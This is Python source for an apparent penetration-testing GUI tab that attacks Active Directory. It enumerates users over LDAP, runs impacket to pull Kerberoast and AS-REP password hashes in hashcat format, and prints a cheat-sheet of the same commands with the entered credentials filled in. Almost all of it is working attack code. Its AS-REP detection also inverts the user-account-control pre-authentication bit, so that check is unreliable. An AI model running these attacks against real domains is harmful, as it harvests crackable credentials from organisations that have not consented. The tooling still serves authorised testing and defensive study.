"""Active Directory: LDAP enumeration, Kerberoast and AS-REP roasting."""

import shutil
import subprocess

from utils import BaseTab


class AdTab(BaseTab):
    def __init__(self, parent):
        super().__init__(parent, "AD Attacks",
                         "Enumerate Active Directory over LDAP (users, SPNs, "
                         "pre-auth flags) and run Kerberoast / AS-REP roasting via "
                         "impacket. Needs ldap3 and impacket for live actions; "
                         "the Commands button always prints the exact commands.")

        self.label("DC")
        self.dc = self.entry(16)
        self.dc.insert(0, "10.0.0.10")
        self.label("domain")
        self.domain = self.entry(18)
        self.domain.insert(0, "corp.local")
        self.label("user")
        self.user = self.entry(14)
        self.label("password")
        self.password = self.entry(14)

        row2 = self.add_row()
        for text, cmd in [
            ("LDAP Users", self.do_ldap),
            ("Kerberoast", self.do_kerberoast),
            ("AS-REP Roast", self.do_asrep),
            ("Commands", self.do_commands),
            ("Clear", self.clear),
        ]:
            from tkinter import ttk
            ttk.Button(row2, text=text, command=cmd).pack(side="left", padx=(0, 6))

        self.log("[ad] fill DC/domain/creds. LDAP Users lists accounts and flags "
                 "kerberoastable SPNs and AS-REP-able (no preauth) users.")

    def add_row(self):
        from tkinter import ttk
        row = ttk.Frame(self)
        row.pack(fill="x", pady=(0, 6), before=self.output)
        return row

    def _base_dn(self) -> str:
        return ",".join("DC=" + p for p in self.domain.get().strip().split("."))

    # -- LDAP enumeration ---------------------------------------------------
    def do_ldap(self):
        self.run_bg(self._ldap)

    def _ldap(self):
        try:
            from ldap3 import Server, Connection
        except ImportError:
            self.log("[!] pip install ldap3")
            return
        dc = self.dc.get().strip()
        domain = self.domain.get().strip()
        user = self.user.get().strip()
        pw = self.password.get()
        try:
            server = Server(dc)
            if user:
                conn = Connection(server, user=f"{user}@{domain}", password=pw,
                                  auto_bind=True)
            else:
                conn = Connection(server, auto_bind=True)
            conn.search(
                self._base_dn(),
                "(&(objectClass=user)(objectCategory=person))",
                attributes=["sAMAccountName", "servicePrincipalName",
                            "userAccountControl", "memberOf", "description"])
            self.log(f"[+] {len(conn.entries)} user objects")
            for e in conn.entries:
                name = e.sAMAccountName.value
                uac = e.userAccountControl.value or 0
                spns = e.servicePrincipalName.values if e.servicePrincipalName else []
                flags = []
                if spns:
                    flags.append("KERBEROASTABLE")
                if not (uac & 0x400000):
                    flags.append("NO_PREAUTH/AS-REP")
                desc = e.description.value if e.description else ""
                self.log(f"[+] {name}  {(' '.join(flags)) or '-'}  {desc or ''}")
                for spn in spns:
                    self.log(f"      spn: {spn}")
            conn.unbind()
        except Exception as e:
            self.log(f"[!] {e}")

    # -- impacket helpers ---------------------------------------------------
    def _impacket(self, names: list[str]) -> str | None:
        for n in names:
            p = shutil.which(n)
            if p:
                return p
        return None

    def do_kerberoast(self):
        self.run_bg(self._kerberoast)

    def _kerberoast(self):
        exe = self._impacket(["impacket-GetUserSPNs", "GetUserSPNs.py"])
        domain, user, pw, dc = (self.domain.get().strip(), self.user.get().strip(),
                                self.password.get(), self.dc.get().strip())
        if not exe:
            self.log("[!] impacket not installed -> pip install impacket")
            self.log(f"    impacket-GetUserSPNs {domain}/{user}:{pw} -dc-ip {dc} "
                     "-request -outputfile kerberoast.txt")
            return
        cmd = [exe, f"{domain}/{user}:{pw}", "-dc-ip", dc, "-request",
               "-outputfile", "kerberoast.txt"]
        self.log(f"[*] {' '.join(cmd)}")
        try:
            r = subprocess.run(cmd, capture_output=True, text=True, timeout=180)
            self.log(r.stdout or r.stderr)
            self.log("[+] hashes saved to kerberoast.txt")
        except Exception as e:
            self.log(f"[!] {e}")

    def do_asrep(self):
        self.run_bg(self._asrep)

    def _asrep(self):
        exe = self._impacket(["impacket-GetNPUsers", "GetNPUsers.py"])
        domain, user, pw, dc = (self.domain.get().strip(), self.user.get().strip(),
                                self.password.get(), self.dc.get().strip())
        if not exe:
            self.log("[!] impacket not installed -> pip install impacket")
            self.log(f"    impacket-GetNPUsers {domain}/{user}:{pw} -dc-ip {dc} "
                     "-request -format hashcat -outputfile asrep.txt")
            return
        cmd = [exe, f"{domain}/{user}:{pw}", "-dc-ip", dc, "-request",
               "-format", "hashcat", "-outputfile", "asrep.txt"]
        self.log(f"[*] {' '.join(cmd)}")
        try:
            r = subprocess.run(cmd, capture_output=True, text=True, timeout=180)
            self.log(r.stdout or r.stderr)
            self.log("[+] hashes saved to asrep.txt")
        except Exception as e:
            self.log(f"[!] {e}")

    def do_commands(self):
        domain, user, pw, dc = (self.domain.get().strip(), self.user.get().strip(),
                                self.password.get(), self.dc.get().strip())
        self.log("[+] AD command cheat-sheet:\n"
                 f"  # users\n"
                 f"  impacket-GetADUsers {domain}/{user}:{pw} -dc-ip {dc} -all\n"
                 f"  # kerberoast\n"
                 f"  impacket-GetUserSPNs {domain}/{user}:{pw} -dc-ip {dc} -request "
                 f"-outputfile kerberoast.txt\n"
                 f"  # as-rep roast\n"
                 f"  impacket-GetNPUsers {domain}/{user}:{pw} -dc-ip {dc} -request "
                 f"-format hashcat -outputfile asrep.txt\n"
                 f"  # ldap whoami / dump\n"
                 f"  ldapsearch -x -H ldap://{dc} -D '{user}@{domain}' -w '{pw}' "
                 f"-b '{self._base_dn()}'")
